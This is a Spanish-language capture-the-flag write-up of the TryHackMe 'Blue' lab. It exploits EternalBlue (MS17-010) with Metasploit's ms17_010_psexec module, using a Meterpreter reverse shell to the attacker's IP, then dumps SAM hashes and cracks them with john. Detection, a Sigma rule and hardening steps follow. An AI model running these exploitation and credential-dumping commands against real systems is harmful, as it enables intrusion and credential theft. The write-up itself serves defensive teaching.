---
title: "TryHackMe: Blue — EternalBlue (MS17-010) y el parche que nadie instaló"
excerpt: "Un Windows sin el parche de marzo de 2017. SMBv1, MS17-010 y una ejecución remota que entrega SYSTEM de una sola vez. La misma falla que movió a WannaCry, paso a paso y con la cara azul."
date: 2026-12-01
categories:
  - writeups
tags:
  - tryhackme
  - windows
  - smb
  - eternalblue
  - ms17-010
  - cve-2017-0144
  - metasploit
  - meterpreter
  - hashdump
  - mitre-t1210
  - purple-team
toc: true
toc_sticky: true
lab:
  platform: TryHackMe
  room: Blue
  os: Windows (caja negra)
tools: [nmap, crackmapexec, metasploit, meterpreter, john]
cover: /assets/images/writeups/blue-metasploit-system.jpg
chain:
  - { l: "Reconocimiento", id: "T1046" }
  - { l: "Explotación SMBv1", id: "T1210" }
  - { l: "Servicio como SYSTEM", id: "T1569.002" }
  - { l: "Volcado de hashes", id: "T1003.002" }
  - { l: "Crackeo del hash NT", id: "T1110.002" }
attack:
  - { id: T1046, name: Network Service Discovery, tactic: Discovery }
  - { id: T1210, name: Exploitation of Remote Services, tactic: Lateral Movement }
  - { id: T1569.002, name: Service Execution, tactic: Execution }
  - { id: T1003.002, name: Security Account Manager, tactic: Credential Access }
  - { id: T1110.002, name: Password Cracking, tactic: Credential Access }
findings:
  - { id: F1, title: "MS17-010 sin parche (EternalBlue)", sev: critica, cvss: "8.1", impact: "Ejecución remota sin autenticación como SYSTEM; explotable de forma automática (gusano)", fix: "Instalar MS17-010 y segmentar SMB", ref: "CVE-2017-0144" }
  - { id: F2, title: "SMBv1 habilitado", sev: alta, impact: "Superficie heredada insegura; habilita la explotación", fix: "Deshabilitar SMBv1 y auditar su uso", ref: "CIS 4" }
  - { id: F3, title: "Sistema operativo sin soporte", sev: alta, impact: "Sin parches de seguridad futuros", fix: "Migrar o aislar el equipo", ref: "CIS 2 / 7" }
  - { id: F4, title: "Contraseña de diccionario (hash NT sin sal)", sev: alta, impact: "Credencial recuperable offline en poco tiempo", fix: "Contraseñas largas y únicas; LAPS para administradores locales", ref: "CWE-521" }
  - { id: F5, title: "SMB (445) alcanzable sin segmentación", sev: media, impact: "Facilita el movimiento lateral", fix: "Firewall y segmentación de red", ref: "CIS 12" }
tldr_en: "An unpatched Windows host with SMBv1 falls to MS17-010 (EternalBlue, CVE-2017-0144): one remote exploit returns NT AUTHORITY\\SYSTEM with no privilege escalation. Credentials are then dumped from the SAM and the weak NT hash is cracked offline. The root cause is patch management, not attacker skill. Includes an SMBv1 audit, a Sigma rule for PsExec-style service installs and hardening steps."
---

> ⚠️ **Lab autorizado.** Sala **Blue** de TryHackMe, máquina de práctica diseñada para ser
> explotada. IPs efímeras como placeholders (`<IP>`). No publico las flags ni la contraseña
> crackeada completa; muestro el método, no la respuesta.

## El objetivo

El segundo equipo del inventario: un **Windows antiguo**. La orden es saber si puede ser
comprometido y con qué nivel de acceso. Spoiler conceptual: esta falla **no necesita escalada**
— entrega **SYSTEM** directamente. Por eso es crítica, y por eso vale la pena entender la
historia detrás.

## Contexto: cuatro meses de 2017

- **14 mar 2017** — Microsoft publica **MS17-010** y corrige la falla.
- **abr 2017** — Shadow Brokers filtra **EternalBlue** (desarrollado por la NSA).
- **12 may 2017** — **WannaCry** lo usa como gusano: +300 000 equipos, 150 países.
- **27 jun 2017** — **NotPetya** lo combina con robo de credenciales.

Entre el parche y WannaCry pasaron **59 días**. El parche existía. Faltó instalarlo. Esa frase
—"funciona bien, nunca lo tocamos"— es el hallazgo número cero.

## 1. Reconocimiento

```bash
nmap -sS -p- -T4 -oN nmap/all.txt <IP>
nmap -sVC -p 135,139,445,3389 -oN nmap/serv.txt <IP>
```

Puertos típicos de Windows: **135/139/445 (SMB/MSRPC)**, **3389 (RDP)**, WinRM y un rango de
puertos efímeros. El objetivo: **445 (SMB)**. `nmap -sV` identifica un **Windows Server 2012 R2**
(TTL 128), y herramientas como `crackmapexec`/`netexec` confirman el detalle que lo condena:

```
(signing:False) (SMBv1:True)
```

## 2. Detección de la vulnerabilidad

El script de Nmap confirma MS17-010 sin explotar nada:

```bash
nmap -p445 --script smb-vuln-ms17-010 <IP>
```

```
| smb-vuln-ms17-010:
|   VULNERABLE: Remote Code Execution ... in Microsoft SMBv1 servers (ms17-010)
|   State: VULNERABLE
|   IDs:  CVE:CVE-2017-0143
```

![Nmap confirma MS17-010 VULNERABLE]({{ '/assets/images/writeups/blue-nmap-ms17010.jpg' | relative_url }})
*El script `smb-vuln-ms17-010` marca el host como VULNERABLE y cita CVE-2017-0143 — sin lanzar el exploit.*

> **Para el informe:** CVE-2017-0143 / **CVE-2017-0144** · CVSS ~8.1 (alto) · boletín
> **MS17-010** (14 mar 2017). Todo hallazgo se cita con su CVE, su CVSS y el parche que lo corrige.

## 3. Explotación con Metasploit

El exploit abre la puerta; el **payload** es lo que haces una vez dentro. Los separo a
propósito:

```
use exploit/windows/smb/ms17_010_psexec
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set RHOSTS <IP_objetivo>
set LHOST  <IP_kali>     # tu IP de la VPN (tun0): el objetivo sale hacia ti
set LPORT  4444
exploit
```

Resultado: `SYSTEM session obtained!` y una **sesión Meterpreter**. Confirmo el privilegio:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

![ms17_010_psexec abre una sesión Meterpreter como SYSTEM]({{ '/assets/images/writeups/blue-metasploit-system.jpg' | relative_url }})
*El módulo `ms17_010_psexec` entrega una sesión Meterpreter y `getuid` confirma `NT AUTHORITY\SYSTEM`: sin escalada.*

**Reverse vs bind:** uso `reverse_tcp` porque el objetivo sale hacia mí (los firewalls vigilan
lo que entra, rara vez lo que sale). **Staged vs non-staged:** `.../meterpreter/reverse_tcp`
(con `/`) viaja por etapas; `meterpreter_reverse_tcp` (con `_`) va completo de una vez.

### Nota: de una shell cualquiera a Meterpreter

Si el acceso inicial hubiera sido una shell plana (no Meterpreter), el puente es:

```
Ctrl+Z                                   # mandar la shell a segundo plano
use post/multi/manage/shell_to_meterpreter
set SESSION 1
run
```

Una shell te deja "hablar" con Windows; Meterpreter te da la caja de herramientas
(`hashdump`, `migrate`, etc.) encima de ese acceso.

## 4. Volcado y crackeo de credenciales

Ya como SYSTEM, vuelco los hashes NTLM de la SAM:

```
meterpreter > hashdump
Administrator:500:...:<hash NT>:::
Guest:501:...:<vacío>:::
<usuario>:1002:...:<hash NT>:::
```

El hash NT del usuario no-default no tiene sal, así que cae con diccionario:

```bash
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
# (o hashcat -m 1000)
```

La contraseña recuperada resultó ser una palabra débil de `rockyou` (la enmascaro: `al****22`).
Dato de reporte: el crackeo no prueba *quién* es nadie; prueba que **la contraseña era débil**.

## 5. Flags

Desde la sesión SYSTEM, localizo las tres flags:

```
dir C:\flag*.txt /s /b
```

Están en la raíz de `C:\`, en `C:\Windows\System32\config\` (la ubicación de la SAM) y en los
documentos del usuario. No publico los valores: resuélvelo tú. Los nombres de las flags, de
hecho, **cuentan la lección**: acceder a la máquina, el valor de la base SAM, y lo que esconde
la carpeta de un administrador.

## La cadena, de un vistazo

```
nmap → 445/SMBv1 → MS17-010 (CVE-2017-0144) → ms17_010_psexec → Meterpreter
     → NT AUTHORITY\SYSTEM → hashdump → crackeo del hash NT → flags
```

Sin escalada: la falla entrega SYSTEM de una vez.

## Purple team: cómo lo detecto y lo mitigo

**Detección (blue):**
- **Explotación de servicio remoto** (MITRE **T1210**). La firma de EternalBlue sobre SMBv1 es
  detectable por un **IDS/IPS** (Suricata/Snort tienen reglas MS17-010).
- Tráfico **SMBv1** en la red es, por sí solo, una bandera roja en 2026.
- Creación de servicios/procesos anómalos vía `psexec` → telemetría de EDR y eventos de Windows
  (Service Control Manager 7045).

**Mitigación (CIS / NIST):**
- **Instalar MS17-010.** Existía 59 días antes de WannaCry. La gestión de parches no es opcional.
- **Deshabilitar SMBv1** por completo: es antiguo, inseguro y casi nunca necesario.
- **Aislar o retirar sistemas sin soporte**: sin parches nuevos, la puerta no se puede cerrar.
- **Firewall: SMB solo donde se necesita** y **segmentar la red** — un gusano no salta a donde
  no hay ruta (así se cortaron WannaCry/NotPetya).
- **Contraseñas robustas**: el hash NT sin sal cae en segundos; una clave fuerte encarece el
  crackeo.
- **Monitorear y alertar**: un SIEM/IDS bien afinado ve la firma antes que el impacto.

## Purple team a fondo, técnica por técnica

Los artefactos son **plantillas de laboratorio**: valídalas en tu entorno antes de producción.

{% capture pt_a %}
Un único paquete SMBv1 malformado contra un servidor sin MS17-010 ejecuta código remoto con
privilegios de **SYSTEM**, sin credenciales previas.
{% endcapture %}
{% capture pt_d %}
**1. Auditar quién usa SMBv1** (sin romper nada) y revisar el log de auditoría:

```powershell
Set-SmbServerConfiguration -AuditSmb1Access $true -Force
Get-WinEvent -LogName "Microsoft-Windows-SMBServer/Audit" | Where-Object Id -eq 3000
```

**2. En red:** un IDS/IPS (Suricata o Snort con el ruleset de Emerging Threats) trae firmas
para EternalBlue; verifica el SID en tu ruleset. SMBv1 en tu red ya es una alerta por sí sola.

**3. Verificación defensiva** (sin explotar), el mismo script del ataque, ahora como control:

```bash
nmap -p445 --script smb-vuln-ms17-010 <IP>
```
{% endcapture %}
{% capture pt_m %}
Comprobar y deshabilitar SMBv1 en el servidor:

```powershell
Get-SmbServerConfiguration | Select-Object EnableSMB1Protocol
Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force
```

Instalar **MS17-010**, aislar o retirar el equipo si ya no tiene soporte, y limitar 445 con
firewall y segmentación.
{% endcapture %}
{% include purple.html title="Explotación de SMBv1 (EternalBlue)" tid="T1210" a=pt_a d=pt_d m=pt_m %}

{% capture pt_a %}
El módulo `ms17_010_psexec` instala un servicio temporal para ejecutar el payload. Es la
misma mecánica que PsExec.
{% endcapture %}
{% capture pt_d %}
Un servicio nuevo es el rastro: **evento 7045** del Service Control Manager en el log
`System`. Regla Sigma de ejemplo (experimental):

```yaml
title: Servicio instalado con ruta tipo PsExec o Metasploit
id: 9f4cc50b-6697-4ce3-ba11-925f63b613b4
status: experimental
description: Servicio cuya ruta apunta a ADMIN$ o ejecuta cmd vía %COMSPEC%, patrón típico de PsExec y de ms17_010_psexec.
references:
  - https://attack.mitre.org/techniques/T1569/002/
author: Luis Rodriguez
date: 2026/12/01
tags:
  - attack.execution
  - attack.t1569.002
logsource:
  product: windows
  service: system
detection:
  selection:
    Provider_Name: Service Control Manager
    EventID: 7045
  imagepath:
    ImagePath|contains:
      - 'ADMIN$'
      - '%COMSPEC%'
  condition: selection and imagepath
falsepositives:
  - Herramientas de administración remota legítimas
level: medium
```
{% endcapture %}
{% capture pt_m %}
- Bloquear 445 entre estaciones y hacia el perímetro.
- EDR con respuesta ante servicios creados desde recursos administrativos remotos.
- Restringir quién puede crear servicios de forma remota.
{% endcapture %}
{% include purple.html title="Ejecución vía servicio (estilo PsExec)" tid="T1569.002" a=pt_a d=pt_d m=pt_m %}

{% capture pt_a %}
Como SYSTEM, `hashdump` extrae los hashes NT de la SAM y `john` recupera la contraseña débil
con diccionario.
{% endcapture %}
{% capture pt_d %}
- **Sysmon, evento 10 (ProcessAccess)**: accesos a `lsass.exe` desde procesos inesperados.
- **Seguridad, evento 4672**: privilegios especiales asignados a cuentas que no deberían tenerlos.
- Detección en EDR de volcado de credenciales (comportamiento, no solo firmas).
{% endcapture %}
{% capture pt_m %}
- Contraseñas **largas y únicas**; el hash NT no lleva sal, la longitud es la defensa.
- **LAPS** para que cada equipo tenga una contraseña de administrador local distinta.
- Protección de LSASS (`RunAsPPL`) y Credential Guard donde el sistema lo soporte; en
  sistemas antiguos la mitigación real es retirarlos o aislarlos.
{% endcapture %}
{% include purple.html title="Volcado y crackeo de credenciales" tid="T1003.002 / T1110.002" a=pt_a d=pt_d m=pt_m %}

## Hallazgos

{% include hallazgos.html %}

El CVSS 8.1 es el publicado para CVE-2017-0144; la severidad **crítica** de este informe
refleja el contexto: sin autenticación, entrega SYSTEM y es explotable en cadena
(WannaCry), por eso se prioriza por encima de lo que sugiere el número.

## Conclusión

Blue no cayó por un hacker genial, sino por **un parche que nadie instaló**. La parte técnica
—EternalBlue, Meterpreter, `hashdump`— es espectacular, pero el hallazgo real es de gestión:
inventario, soporte y parcheo. El exploit es la consecuencia; la causa es el "nunca lo tocamos".
